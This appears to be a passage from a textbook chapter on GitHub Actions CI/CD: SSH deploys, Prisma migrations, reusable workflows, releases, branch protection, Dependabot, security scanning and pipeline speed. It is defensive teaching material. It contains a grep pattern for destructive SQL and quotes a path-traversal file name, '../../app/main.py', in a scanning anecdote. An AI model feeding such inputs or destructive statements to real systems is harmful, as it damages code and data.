With `command=`, whatever the client asks to run, the server runs `/srv/nox/deploy.sh` and puts the requested text into the variable `SSH_ORIGINAL_COMMAND`. A stolen CI key can then only deploy an image, not open a shell.

```bash
#!/usr/bin/env bash
# /srv/nox/deploy.sh: the only thing the CI key may run
set -euo pipefail

TAG="${SSH_ORIGINAL_COMMAND:-}"
# Accept only tags like sha-3f9c2ab (7 to 40 hex characters): no shell tricks
if [[ ! "$TAG" =~ ^sha-[0-9a-f]{7,40}$ ]]; then
  echo "refusing tag: '$TAG'" >&2
  exit 64
fi

cd /srv/nox
cp .env .env.previous                       # remember the old tag for rollback
sed -i "s/^IMAGE_TAG=.*/IMAGE_TAG=$TAG/" .env

docker compose pull api
docker compose run --rm api npx prisma migrate deploy   # see section 34.23
docker compose up -d --wait api             # waits for the health check to pass
docker image prune -f                       # remove old, unused images
echo "deployed $TAG"
```

The server's `compose.yaml` reads the tag from `.env`:

```yaml
# /srv/nox/compose.yaml (excerpt)
services:
  api:
    image: ghcr.io/willaye/nox-api:${IMAGE_TAG}
    env_file: api.env                       # real secrets live on the server
    healthcheck:
      test: ['CMD', 'node', 'dist/health-check.js']
      interval: 10s
      retries: 5
```

For a private image, log the server in to GHCR once with a personal access token that has only `read:packages` (Chapter 33).

#### The deploy job

```yaml
  deploy-vps:
    needs: image
    runs-on: ubuntu-latest
    environment:
      name: production
      url: https://api.nox.example.pk
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - name: Configure SSH
        env:
          SSH_KEY: ${{ secrets.DEPLOY_SSH_KEY }}
          KNOWN_HOSTS: ${{ secrets.DEPLOY_KNOWN_HOSTS }}
        run: |
          install -m 700 -d ~/.ssh
          printf '%s\n' "$SSH_KEY" > ~/.ssh/id_ed25519
          chmod 600 ~/.ssh/id_ed25519
          printf '%s\n' "$KNOWN_HOSTS" > ~/.ssh/known_hosts

      - name: Deploy
        env:
          HOST: ${{ vars.DEPLOY_HOST }}
          TAG: sha-${{ github.sha }}
        run: ssh "deploy@$HOST" "$TAG"

      - name: Smoke test
        run: >
          curl --fail --silent --show-error
          --retry 10 --retry-delay 6 --retry-all-errors
          https://api.nox.example.pk/health

      - name: Remove the key
        if: always()
        run: rm -f ~/.ssh/id_ed25519
```

The tag here must match a tag the image job pushed. `type=sha` produces the short SHA by default, so either add `type=sha,format=long` to the metadata rules (which produces `sha-<full 40-character SHA>`) or pass the short tag as a job output. The regular expression in `deploy.sh` accepts both lengths.

> **Difference:** **push-based vs pull-based deploys.** In a **push-based** deploy (this section), CI connects to the server and tells it what to run; it is simple, but CI needs a key that can reach production. In a **pull-based** deploy, a program on the server (or in a Kubernetes cluster, the GitOps tools of Chapter 35) watches the registry or a Git repository and updates itself; CI never touches the server. Push-based is the right start for one or two VPSs.

> **Warning:** Never disable host key checking (`StrictHostKeyChecking=no`) to make the SSH error go away. Without a known host key, an attacker who redirects the connection receives your deploy command and can serve you a fake server. Store the output of `ssh-keyscan` from a trusted network as a secret and update it when the server is rebuilt.

> **Common mistake:** Deploying with a key that belongs to `root` or to your personal account. If the CI secret leaks, the attacker owns the server. Use a dedicated deploy user, a dedicated key, a `command=` restriction, and keep the key in the protected `production` environment so only approved `main` deploys can read it.

> **Real-world example:** When a NOX release broke alert delivery, rollback was one command on the server: `cp .env.previous .env && docker compose up -d --wait api`. The previous image was still in the registry under its SHA tag, so nothing had to be rebuilt, and the rollback took under a minute. Later the team added a `workflow_dispatch` input `tag` to the deploy workflow, so a rollback is just "Run workflow" with the old SHA.

> **In one line:** Deploy to Railway with its Git integration or `railway up`, and to a VPS by pushing an image and running one restricted, input-checked deploy script over SSH with a pinned host key.

> **Looking ahead:** Long-lived deploy keys and cloud passwords stored as secrets are slowly being replaced by short-lived credentials. AWS, Google Cloud, Azure, PyPI and npm already accept OpenID Connect tokens from GitHub Actions, so a workflow can prove who it is and receive access for a few minutes without any stored secret. Expect more hosting platforms to accept these tokens, and expect SSH access for deploys to move toward short-lived certificates instead of keys copied into secrets. What to learn now: set up OIDC for one cloud deploy, and learn how to limit its trust policy to one repository, branch and environment.

## 34.23 Database migrations in pipelines, safely

Code deploys are easy to undo: start the previous image. Database migrations are not. A dropped column is gone, and a migration that locks a big table can stop the whole app. So migrations get their own rules in a pipeline.

> **The problem it solved:** Early web teams changed production databases by hand: someone opened a SQL console on release night and ran a script from an e-mail. Steps were forgotten, run twice or run in the wrong order. Rails Active Record migrations (mid-2000s) made schema changes versioned files that a tool applies in order and records in a table, and tools such as Flyway, Liquibase and Prisma Migrate brought the same idea to other stacks. CI/CD then made "apply pending migrations" an automatic step of every deploy.

### When migrations run

```text
 1. image built and tested      (migrations already applied to an
                                 empty test database in CI, 34.17)
 2. backup / snapshot of the production database
 3. prisma migrate deploy        ONE runner, concurrency group
 4. start the new app version    old version still running until
                                 the new one is healthy
 5. health check, smoke test
```

The rules behind this order:

- **Run migrations once, from one place.** Not in the app's start command: with three replicas, three containers would race to migrate. Run it as one deploy step, inside the deploy concurrency group so two deploys cannot migrate at the same time.
- **Migrate before the new code starts.** The new code expects the new schema.
- **The old code must still work with the new schema,** because for a short time (and after a rollback) the old version runs against it. This is the reason for the expand and contract pattern below.
- **Back up first.** Managed databases offer point-in-time recovery; on a VPS, run `pg_dump` before migrating (Chapter 29).
- **Use `migrate deploy`, never `migrate dev` or `db push`,** outside your laptop. `migrate deploy` only applies committed migration files; it never generates SQL or resets data.

### Expand and contract

A breaking change, such as renaming `phone` to `phoneNumber` on the BloodBridge `Donor` table, is split into releases that are each safe to roll back:

| Release | Migration | Code |
|---|---|---|
| 1. Expand | Add `phoneNumber` (nullable) | Write both columns, read the old one |
| 2. Backfill | Copy `phone` into `phoneNumber` in batches | Same |
| 3. Switch | Make `phoneNumber` `NOT NULL` | Read and write only the new column |
| 4. Contract | Drop `phone` | Same |

At every step, both the current and the previous version of the code work against the schema. Only the last migration destroys data, and it runs days later, when nobody needs to roll back to a version that reads `phone`.

### A guard for dangerous migrations

A pull request job can flag new migration files that contain destructive SQL, so a human looks at them on purpose:

```yaml
  migration-guard:
    if: github.event_name == 'pull_request'
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
        with:
          fetch-depth: 0                 # full history, to diff against the base
          persist-credentials: false
      - name: Look for destructive SQL in new migrations
        env:
          BASE: ${{ github.event.pull_request.base.sha }}
        run: |
          files="$(git diff --name-only --diff-filter=A "$BASE" HEAD \
            -- 'apps/api/prisma/migrations/*/migration.sql')"
          [ -z "$files" ] && { echo "No new migrations"; exit 0; }
          echo "New migrations:"; echo "$files"
          if grep -n -i -E 'DROP (TABLE|COLUMN)|ALTER COLUMN .* TYPE|TRUNCATE' $files; then
            echo "::error::Destructive migration. Add 'migration-reviewed' after review."
            exit 1
          fi
```

Combine it with a label check (`contains(github.event.pull_request.labels.*.name, 'migration-reviewed')` in the job's `if:`) and add `labeled` to the PR event types, so the job is re-run when the label is added.

### Running `migrate deploy` in the pipeline

The production database is usually **not** reachable from GitHub's runners, and it should not be. Two common setups:

| Setup | Where `migrate deploy` runs | Notes |
|---|---|---|
| VPS with Compose | On the server, `docker compose run --rm api npx prisma migrate deploy` (section 34.22) | The database stays on a private network |
| Managed platform | A pre-deploy command on the platform (Railway, Render and others offer one), or a job with the database URL from the protected environment | Allow the runner's access only if the provider supports IP rules or a private tunnel |

Running it from the image needs the Prisma CLI, `prisma.config.ts` and the `prisma/migrations` folder inside that image. If your runtime stage removes development dependencies and `prisma` is one of them, add a small `migrate` stage to the Dockerfile with the CLI and the migrations, and run that target instead.

> **Difference:** **`prisma migrate deploy` vs `prisma migrate dev` vs `prisma db push`.** `migrate deploy` applies committed migration files that have not run yet, and nothing else: it is the only one for CI, staging and production. `migrate dev` creates new migration files from schema changes, can ask to reset the database, and is for your laptop. `db push` changes the database to match the schema with **no migration files at all**, which is fine for prototypes and throwaway databases but leaves production without a history.

> **Warning:** A migration that takes a strong lock on a large table (adding a column with a volatile default, creating an index without `CONCURRENTLY`, changing a column type) can block every query for minutes while it runs. Test big migrations on a copy of production-sized data, and use PostgreSQL's non-blocking forms where they exist (Chapter 29).

> **Common mistake:** Putting `npx prisma migrate deploy && node dist/main.js` in the container's start command. Every restart and every replica tries to migrate, a failed migration puts the container into a restart loop, and two replicas can race. Run migrations as one explicit step of the deploy.

> **Real-world example:** BloodBridge's switch from a free-text `city` column to a `cityId` foreign key used expand and contract over two weeks. The contract migration, `DROP COLUMN city`, was blocked by the migration guard until you added the `migration-reviewed` label, and the deploy job took a `pg_dump` before running it. Rolling the code back at any point during those two weeks would have been safe.

> **In one line:** Apply migrations once per deploy with `migrate deploy`, after a backup and before the new code starts, keep every migration compatible with the previous code by using expand and contract, and make destructive SQL need a human.

## 34.24 Reusable workflows and composite actions

The NestJS, Next.js and NOX dashboard workflows all start with the same five steps. Copying them into every file means fixing every file when something changes. GitHub Actions has two ways to share them.

### Composite actions: share steps

A **composite action** is a folder with an `action.yml` that lists steps. A job uses it like any other action.

```yaml
# .github/actions/setup-project/action.yml
name: Set up the project
description: Install Node from .nvmrc and run npm ci in a folder
inputs:
  working-directory:
    description: Folder that contains package.json
    required: false
    default: .
runs:
  using: composite
  steps:
    - uses: actions/setup-node@v7
      with:
        node-version-file: ${{ inputs.working-directory }}/.nvmrc
        cache: npm
        cache-dependency-path: ${{ inputs.working-directory }}/package-lock.json
    - run: npm ci
      shell: bash                              # composite run steps must set a shell
      working-directory: ${{ inputs.working-directory }}
```

```yaml
# in any workflow of the same repository
steps:
  - uses: actions/checkout@v7                 # checkout first: the action is in the repo
    with:
      persist-credentials: false
  - uses: ./.github/actions/setup-project
    with:
      working-directory: apps/api
  - run: npm test
    working-directory: apps/api
```

### Reusable workflows: share whole jobs

A **reusable workflow** is a normal workflow file with `on: workflow_call`. Other workflows call it in place of a job, passing inputs and secrets.

```yaml
# .github/workflows/deploy-env.yml
name: Deploy to an environment
on:
  workflow_call:
    inputs:
      environment:
        type: string
        required: true
      tag:
        type: string
        required: true
    secrets:
      DEPLOY_SSH_KEY:
        required: true
      DEPLOY_KNOWN_HOSTS:
        required: true

permissions:
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: ${{ inputs.environment }}    # protection rules apply here
    concurrency:
      group: deploy-${{ inputs.environment }}
      cancel-in-progress: false
    steps:
      - run: echo "Deploying ${{ inputs.tag }} to ${{ inputs.environment }}"
      # ... the SSH steps from section 34.22
```

```yaml
# .github/workflows/deploy.yml (caller)
jobs:
  staging:
    uses: ./.github/workflows/deploy-env.yml
    with:
      environment: staging
      tag: sha-${{ github.sha }}
    secrets: inherit                          # pass all secrets this caller can see
```

| | Composite action | Reusable workflow |
|---|---|---|
| Shares | Steps inside a job | One or more whole jobs |
| Used with | `uses:` in a **step** | `uses:` in place of a **job** |
| Own runner, services, environment | No, uses the caller's job | Yes |
| Secrets | Passed as inputs | `secrets:` or `secrets: inherit` |
| Logs | Grouped inside the caller's step | Separate jobs, named `caller / called` |

> **Difference:** **composite action vs reusable workflow.** Reach for a **composite action** when several jobs repeat the same few steps (setup, install, log in). Reach for a **reusable workflow** when several workflows or repositories repeat whole jobs with their own runners and environments, such as "deploy to environment X". Both can live in a shared repository and be called as `org/repo/.github/workflows/file.yml@v1` or `org/repo/path@v1`.

> **Common mistake:** Using `uses: ./.github/actions/setup-project` before `actions/checkout`. The local action is a file in the repository, so without checkout the runner fails with "Can't find 'action.yml'". Checkout is always first.

> **In one line:** Composite actions share steps inside a job, reusable workflows share whole jobs with their own runners and environments, and both remove copy-and-paste from your pipelines.

## 34.25 Release automation and versioning

A **release** is a named, numbered version of your software: `v1.4.0` of the NOX API, `1.4.0+12` of the BloodBridge app. Releases let users, app stores and your own rollback scripts refer to "that exact version".

### Semantic versioning

Most projects use **semantic versioning** (SemVer): `MAJOR.MINOR.PATCH`.

| Part | Increase when | Example |
|---|---|---|
| MAJOR | You break compatibility (a removed endpoint, a changed response shape) | `1.9.3` → `2.0.0` |
| MINOR | You add a feature in a compatible way | `1.4.2` → `1.5.0` |
| PATCH | You fix a bug in a compatible way | `1.4.2` → `1.4.3` |

Versions before `1.0.0` are treated as unstable: anything may change. A Flutter version such as `1.4.0+12` adds a **build number** after `+`, which Android uses as `versionCode` and iOS as `CFBundleVersion`.

### Conventional commits

Release tools can work out the next version from commit messages if they follow **Conventional Commits** (Chapter 32):

```text
fix(alerts): retry SMS fallback on gateway timeout        → PATCH
feat(devices): add remote lock schedule                   → MINOR
feat(api)!: return distances in metres, not kilometres    → MAJOR (! = breaking)
docs: explain the alert lifecycle                         → no release
chore(deps): bump @nestjs/core                            → no release
```

With squash merges, the **pull request title** becomes the commit message, so check PR titles in CI rather than every commit.

### release-please

**release-please** (by Google) reads conventional commits on `main` and keeps one open **release pull request** that bumps the version in `package.json`, updates `CHANGELOG.md` and lists the changes. When you merge that PR, it tags the commit and creates a GitHub Release.

```yaml
# .github/workflows/release.yml
name: Release

on:
  push:
    branches: [main]

permissions:
  contents: write          # create tags and releases
  pull-requests: write     # open and update the release PR

jobs:
  release-please:
    runs-on: ubuntu-latest
    outputs:
      created: ${{ steps.release.outputs.release_created }}
      tag: ${{ steps.release.outputs.tag_name }}
    steps:
      - id: release
        uses: googleapis/release-please-action@v4
        with:
          release-type: node          # bumps package.json and writes CHANGELOG.md

  publish:
    needs: release-please
    if: needs.release-please.outputs.created == 'true'
    runs-on: ubuntu-latest
    permissions:
      contents: write
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - run: echo "Build and deploy ${{ needs.release-please.outputs.tag }} here"
```

```text
 feat/fix commits merged to main
            │
            ▼
 release-please opens/updates "chore(main): release 1.5.0"
            │  (you review the changelog, merge when ready)
            ▼
 merge → tag v1.5.0 + GitHub Release with notes
            │  release_created == 'true' in the same run
            ▼
 publish job: build image 1.5.0, deploy
```

The `publish` job runs in the **same workflow** on purpose. The tag is created with `GITHUB_TOKEN`, and events made with that token do not start other workflows (section 34.13), so an `on: push: tags` workflow would never run.

### Simpler: tag by hand, release with `gh`

For a small project, a manual tag plus generated notes is enough:

```bash
npm version minor -m "chore: release %s"      # 1.4.2 → 1.5.0, commits and tags v1.5.0
git push --follow-tags
```

```yaml
# .github/workflows/tag-release.yml
on:
  push:
    tags: ['v*']
permissions:
  contents: write
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - env:
          GH_TOKEN: ${{ github.token }}
        run: >
          gh release create "$GITHUB_REF_NAME" --repo "$GITHUB_REPOSITORY"
          --generate-notes --verify-tag
```

`--generate-notes` writes the release notes from the merged pull requests since the last release, and `--verify-tag` refuses to create a new tag if the one you named does not exist.

> **Difference:** **Git tag vs GitHub Release.** A **tag** is a Git object: a name pointing to one commit, available to anyone who clones. A **GitHub Release** is a GitHub page built on a tag, with notes, attached files (an APK, a binary) and a "latest" marker. Every release has a tag; not every tag needs a release.

> **Difference:** **release-please vs semantic-release vs Changesets.** **release-please** opens a release PR, so a human chooses when to release. **semantic-release** releases automatically on every qualifying merge, which suits libraries with continuous deployment. **Changesets** asks each PR to include a small file describing its change and version bump, which suits monorepos with many packages. For apps, release-please's review step is usually the most comfortable.

> **Common mistake:** Keeping the version only in a Git tag while `package.json` still says `0.0.1`, or bumping `pubspec.yaml` by hand and forgetting the build number. Let one tool own the version, and let CI derive build numbers (`github.run_number`) so they always increase.

> **In one line:** Number releases with semantic versioning, derive the next version from conventional commits with a tool such as release-please, and build and deploy the release in the same workflow that creates the tag.

## 34.26 Branch protection and required checks

A green tick is only useful if a red cross **stops** the merge. **Branch protection** makes GitHub enforce rules on a branch such as `main`.

### Rulesets

The modern way to protect branches is a **ruleset** (**Settings → Rules → Rulesets → New branch ruleset**). A ruleset targets branches by pattern (for example the default branch), can be switched between **Active** and **Evaluate** (report only), and can list roles or apps that may bypass it. Older repositories use **classic branch protection rules** under **Settings → Branches**; they offer much the same rules.

The rules a team project should turn on for `main`:

| Rule | Effect |
|---|---|
| **Require a pull request before merging** | No direct pushes; optionally 1 or more approvals, and "dismiss stale approvals when new commits are pushed" |
| **Require status checks to pass** | Choose the checks by name, e.g. `Lint, unit, migrations, e2e` |
| Require branches to be up to date | The PR must include the latest `main` before merging (or use a merge queue) |
| **Block force pushes** | Nobody rewrites `main`'s history |
| **Restrict deletions** | Nobody deletes `main` |
| Require review from Code Owners | Changes to `.github/workflows/` need the owner listed in `CODEOWNERS` |
| Require linear history | Only squash or rebase merges |
| Require signed commits | Every commit must carry a verified signature |

### Naming the required checks

A required check is matched by **name**: the job's `name:` (or its id if it has no name). With a matrix, each combination is its own check (`Test (Node 26, ubuntu-latest)`), so changing a matrix value silently changes the check names. Two habits keep this manageable:

```yaml
# A single "gate" job that depends on everything: require only this one check
  ci-ok:
    name: CI passed
    if: always()                       # report even when a dependency failed
    needs: [quality, build, e2e]
    runs-on: ubuntu-latest
    steps:
      - name: Fail if any needed job failed or was cancelled
        if: contains(needs.*.result, 'failure') || contains(needs.*.result, 'cancelled')
        run: exit 1
      - run: echo "All required jobs passed or were skipped on purpose"
```

`needs.*.result` is the list of results of every needed job. Jobs skipped by their own `if:` count as `skipped`, which the gate accepts, so this also solves the monorepo `paths` problem from section 34.6: keep the workflow always running, skip jobs inside it, and require only `CI passed`.

### Merge queues

When many PRs merge each day, "require branches to be up to date" means every PR must be rebased and re-tested after each merge. A **merge queue** does this for you: approved PRs join a queue, GitHub tests each one combined with the PRs ahead of it, and merges them in order. Workflows that provide required checks must also listen to the queue's event:

```yaml
on:
  pull_request:
  merge_group:          # run required checks on the queued merge commit
```

> **Difference:** **required status checks vs required reviews.** A **required check** is a machine's verdict: the named job must succeed on the PR's latest commit. A **required review** is a person's verdict: someone with write access must approve. Checks catch broken code; reviews catch wrong code. Use both on `main`.

> **Common mistake:** Requiring a check that only runs for some file paths. When a PR touches only `README.md`, the check never starts and the PR waits forever for "Expected — waiting for status to be reported". Require a gate job from a workflow that always runs.

> **Real-world example:** The Pillpoint repository requires `CI passed`, one approval, and Code Owner review for `apps/api/prisma/` and `.github/`. A freelance contributor once opened a PR that also changed `deploy.yml` to print environment variables "for debugging". The PR could not be merged without your review as Code Owner of `.github/`, and you caught it.

> **In one line:** Protect `main` with a ruleset that requires pull requests, approvals and named status checks, require a single always-running gate job, and add `merge_group` when you use a merge queue.

> **Looking ahead:** As AI tools help each developer open more pull requests, the number of merges per day into `main` is likely to rise, and rebasing and re-running CI after every merge will not keep up. Expect merge queues, which test approved changes together in order, to become a normal setting even for medium-sized teams, and expect CI to be judged by how quickly it gets a change safely through the queue. What to learn now: keep your required checks fast and reliable, add `merge_group` to them, and remove flaky tests that would block everyone in the queue.

## 34.27 Dependabot

Your projects depend on hundreds of packages, and each one releases fixes and security patches. **Dependabot** is GitHub's built-in bot that opens pull requests to update them.

> **The problem it solved:** Dependencies used to be updated "when someone remembers", which usually meant once a year, in one giant, frightening upgrade. Meanwhile known vulnerabilities sat in production. Dependabot started as an independent service and was acquired by GitHub in 2019. It turns updates into a steady stream of small pull requests that CI tests automatically.

Dependabot has two parts:

- **Dependabot alerts and security updates.** Turned on in **Settings → Code security**. GitHub compares your lock files with its **Advisory Database** and, for a vulnerable package, opens a PR to the fixed version.
- **Version updates.** Configured in `.github/dependabot.yml`. Dependabot checks for new versions on a schedule, even when there is no vulnerability.

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: github-actions        # keeps uses: ...@vN up to date
    directory: /
    schedule:
      interval: weekly
    groups:
      actions:
        patterns: ['*']                      # one PR for all action updates

  - package-ecosystem: npm
    directory: /apps/api
    schedule:
      interval: weekly
      day: monday
      time: '09:00'
      timezone: Asia/Karachi
    open-pull-requests-limit: 5
    cooldown:
      default-days: 3                        # ignore versions younger than 3 days
    groups:
      nestjs:
        patterns: ['@nestjs/*']
      dev-tools:
        dependency-type: development
        update-types: [minor, patch]
    ignore:
      - dependency-name: prisma              # major upgrades are planned by hand
        update-types: ['version-update:semver-major']
      - dependency-name: '@prisma/*'
        update-types: ['version-update:semver-major']
    commit-message:
      prefix: 'chore(deps)'

  - package-ecosystem: pub
    directory: /apps/mobile
    schedule:
      interval: weekly

  - package-ecosystem: uv
    directory: /services/scamshield
    schedule:
      interval: weekly

  - package-ecosystem: docker
    directory: /apps/api                     # bumps FROM node:26-slim and similar
    schedule:
      interval: monthly
```

| Field | Meaning |
|---|---|
| `package-ecosystem` | Which manager: `npm`, `pub`, `pip`, `uv`, `docker`, `github-actions` and others |
| `directory` | Where the manifest lives (`/` for actions means `.github/workflows`) |
| `schedule` | How often to check; `timezone` uses names such as `Asia/Karachi` |
| `groups` | Combine related updates into one PR instead of twenty |
| `ignore` | Skip packages or update types you upgrade by hand |
| `cooldown` | Wait a few days after a release before proposing it, so a broken or malicious release is usually found by others first |
| `open-pull-requests-limit` | At most this many open Dependabot PRs per ecosystem |

### Auto-merging safe updates

Patch updates that pass CI can merge themselves. Dependabot's PRs run with the Dependabot actor and only receive **Dependabot secrets**:

```yaml
# .github/workflows/dependabot-auto-merge.yml
name: Dependabot auto-merge
on: pull_request
permissions:
  contents: write
  pull-requests: write
jobs:
  auto-merge:
    if: github.event.pull_request.user.login == 'dependabot[bot]'
    runs-on: ubuntu-latest
    steps:
      - id: meta
        uses: dependabot/fetch-metadata@v2
      - name: Enable auto-merge for patch updates
        if: steps.meta.outputs.update-type == 'version-update:semver-patch'
        env:
          GH_TOKEN: ${{ github.token }}
          PR_URL: ${{ github.event.pull_request.html_url }}
        run: gh pr merge --auto --squash "$PR_URL"
```

`gh pr merge --auto` does not merge immediately: it turns on GitHub's **auto-merge**, which merges the PR once every required check and review rule in section 34.26 passes. Auto-merge must be enabled in the repository's settings.

> **Difference:** **Dependabot security updates vs version updates.** **Security updates** react to a known vulnerability in a package you use and propose the smallest fixed version; they work even without a config file. **Version updates** follow `dependabot.yml` and propose new versions on a schedule, vulnerable or not. Turn on both: security updates for urgency, version updates so you never fall years behind.

> **Common mistake:** Letting Dependabot PRs pile up unread until there are forty. Group related packages, set a weekly schedule, auto-merge passing patch updates, and spend ten minutes each Monday on the rest. A stale Dependabot PR is worse than none, because it trains everyone to ignore it.

> **Tip:** Renovate is a popular alternative to Dependabot with more configuration options (for example, scheduling, regex-based managers and a dashboard issue). The ideas are the same: small grouped PRs, tested by CI, auto-merged when safe.

> **In one line:** Dependabot opens grouped, scheduled pull requests for npm, pub, uv, Docker and GitHub Actions updates, plus urgent security fixes, and CI plus auto-merge turns safe ones into zero work.

## 34.28 Security scanning: CodeQL, dependency review and secret scanning

Tests check that the code does what you meant. **Security scanning** checks for what you did not mean: an SQL injection, a vulnerable package, an API key in a commit. GitHub offers three scanners that cover different risks.

| Scanner | Looks at | Finds | When |
|---|---|---|---|
| **Code scanning (CodeQL)** | Your source code | Injection, unsafe deserialisation, path traversal, risky workflow patterns | PRs, pushes to `main`, weekly |
| **Dependency review** | The dependency changes in a PR | Newly added packages with known vulnerabilities or disallowed licences | PRs |
| **Secret scanning** | Every commit pushed, plus history | Tokens and keys from hundreds of providers | Continuously; push protection blocks the push |

Code scanning and secret scanning are free for public repositories. For private repositories, they need **GitHub Advanced Security** products (GitHub Code Security and GitHub Secret Protection), which are paid; check your plan.

### CodeQL

**CodeQL** turns your code into a database of its structure and data flow, then runs queries such as "does any value from an HTTP request reach a raw SQL string without passing a sanitiser?". The simplest setup is **default setup** (**Settings → Code security → Code scanning → Set up → Default**), which needs no file. For control, use an **advanced setup** workflow:

```yaml
# .github/workflows/codeql.yml
name: CodeQL

on:
  pull_request:
  push:
    branches: [main]
  schedule:
    - cron: '0 3 * * 1'                 # weekly: new queries find old bugs

permissions:
  contents: read

jobs:
  analyze:
    name: Analyze (${{ matrix.language }})
    runs-on: ubuntu-latest
    permissions:
      contents: read
      security-events: write            # upload results to the Security tab
    strategy:
      fail-fast: false
      matrix:
        language: [javascript-typescript, python, actions]
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: github/codeql-action/init@v4
        with:
          languages: ${{ matrix.language }}
          queries: security-extended    # more queries than the default suite
      - uses: github/codeql-action/analyze@v4
        with:
          category: /language:${{ matrix.language }}
```

JavaScript, TypeScript, Python and GitHub Actions workflows are analysed without building. Compiled languages such as Java, Kotlin and Swift need a build step between `init` and `analyze`, or the `build-mode` input. Results appear under **Security → Code scanning** and as comments on the PR lines that introduce them.

### Dependency review

```yaml
# .github/workflows/dependency-review.yml
name: Dependency review
on: pull_request
permissions:
  contents: read
  pull-requests: write                  # needed for comment-summary-in-pr
jobs:
  review:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: actions/dependency-review-action@v5
        with:
          fail-on-severity: high          # block high and critical vulnerabilities
          deny-licenses: AGPL-3.0, GPL-3.0
          comment-summary-in-pr: on-failure
```

It compares the lock files of the PR with the base branch, so it reports only what **this PR adds**. Dependabot alerts cover what is already in `main`.

### Secret scanning and push protection

Turn on **Secret Protection** under **Settings → Code security**. GitHub then scans pushes for known token formats (OpenAI keys, AWS keys, Stripe keys, GitHub tokens, Google API keys and many more), and many providers are notified so they can revoke leaked keys. **Push protection** goes further: a `git push` that contains a recognised secret is **rejected** before it reaches GitHub, with a message naming the file and line.

```text
remote: error: GH013: Repository rule violations found for refs/heads/feat/sms.
remote: - Push cannot contain secrets
remote:   -- OpenAI API Key ------------------------
remote:     locations:
remote:       - commit: 8c1d2e4
remote:         path: services/scamshield/app/config.py:12
```

> **Warning:** If a secret was ever pushed, **rotate it** (create a new key, revoke the old one) first, and only then think about cleaning history. Removing the commit does not help: forks, clones, caches and bots may already have the value, and scrapers find public keys within minutes.

### Scanning the pipeline and the image

Two more scanners close the gaps:

- **Workflow linters.** `actionlint` (section 34.30) catches mistakes; CodeQL's `actions` language and the open-source tool **zizmor** catch security problems in workflows, such as script injection and `pull_request_target` misuse.
- **Image scanners.** Tools such as Trivy, Grype and Docker Scout list vulnerable OS packages and libraries inside the built image (Chapter 33). Run one after the image build and fail on critical findings that have a fix available.

> **Difference:** **SAST vs SCA vs secret scanning.** **SAST** (static application security testing, here CodeQL) analyses **your own code** for vulnerable patterns. **SCA** (software composition analysis, here Dependabot and dependency review) checks **other people's code** you depend on against databases of known vulnerabilities. **Secret scanning** looks for **credentials** in any file. Each one is blind to what the others see, so use all three.

> **Common mistake:** Treating every scanner alert as either "must fix today" or "noise". Triage instead: fix real issues, dismiss false positives with a reason (the dismissal is recorded), and tune the query suite. A Security tab with 300 ignored alerts hides the one that matters.

> **Real-world example:** ScamShield AI's CodeQL scan flagged a route that built a file path from the uploaded file name to store screenshots for review (`path.join(UPLOAD_DIR, file.filename)`), a path traversal: a name such as `../../app/main.py` could overwrite code. The fix generated a UUID file name and kept the original name only as metadata in PostgreSQL.

> **In one line:** CodeQL scans your code, dependency review blocks vulnerable packages a PR adds, secret scanning with push protection stops keys before they land, and workflow and image scanners cover the pipeline itself.

## 34.29 Speeding up pipelines

A slow pipeline costs more than minutes: people stop waiting for it, merge without it, or batch changes into big risky PRs. Make it fast, in this order.

### 1. Measure first

Open a run and look at the job graph and each step's duration. `gh run view <run-id>` lists jobs with their times, and the **Actions → Performance metrics** view (on supported plans) shows averages per job. Fix the slowest step on the critical path first; speeding up a job that runs in parallel with a slower one changes nothing.

### 2. Do less

| Technique | How |
|---|---|
| Cancel stale runs | `concurrency` with `cancel-in-progress` on PRs (34.15) |
| Skip unrelated work | `paths` filters, or `if:` on jobs with a gate job (34.26) |
| Skip docs-only commits | `paths-ignore: ['**.md', 'docs/**']` |
| Shallow clone | `actions/checkout` fetches one commit by default; only set `fetch-depth: 0` when you need history |
| Fewer matrix combinations | Test apps on the one version they run in production (34.10) |
| Install only what you use | `npx playwright install --with-deps chromium`, not all browsers |
| Build once | Upload `dist/` or push the image once; later jobs download it (34.12, 34.20) |

### 3. Reuse work

- Cache package downloads (`cache: npm`, `pub-cache: true`, `enable-cache: true` for uv) and tool caches such as `.next/cache` (34.11).
- Use Docker layer caching with `cache-from` and `cache-to: type=gha` and order the Dockerfile for the cache (Chapter 33).
- In monorepos, tools such as Nx and Turborepo run tasks only for the packages a change affects, and can share a remote build cache.

### 4. Run in parallel

Split independent checks into jobs that start together, and split one long test suite into **shards**:

```yaml
  e2e:
    runs-on: ubuntu-latest
    strategy:
      fail-fast: false
      matrix:
        shard: [1, 2, 3, 4]
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: ./.github/actions/setup-project
      - run: npx playwright install --with-deps chromium
      - run: npm run build
      - run: npx playwright test --shard=${{ matrix.shard }}/${{ strategy.job-total }}
```

`strategy.job-total` is the number of jobs in the matrix (here 4). Jest and Vitest have the same `--shard=1/4` option. Four shards make a 12-minute suite run in about 3 minutes plus setup, using roughly the same total minutes.

### 5. Use bigger machines when it pays

Standard runners are small. **Larger runners** (more CPU and memory, paid per minute) cut long builds such as Android and Docker multi-stage builds, and ARM runners (`ubuntu-24.04-arm`) build `linux/arm64` images natively instead of through slow emulation.

```text
 Before (sequential, 14 min)       After (parallel, ~5 min)
 ───────────────────────────       ─────────────────────────
 install       2:00                quality    1:30 ─┬─► build  2:00
 lint+types    1:30                                 ├─► e2e 1/4 3:00
 unit          1:00                                 ├─► e2e 2/4 3:00
 build         2:00                                 ├─► e2e 3/4 3:00
 e2e          7:30                                  └─► e2e 4/4 3:00
```

> **Difference:** **parallel jobs vs sharding vs matrix.** **Parallel jobs** run **different** work at the same time (lint and tests). **Sharding** splits **one** test suite into equal parts on several runners. A **matrix** runs the **same** work in different **configurations** (Node 24 and 26). Sharding is usually implemented with a matrix, but its purpose is speed, not coverage.

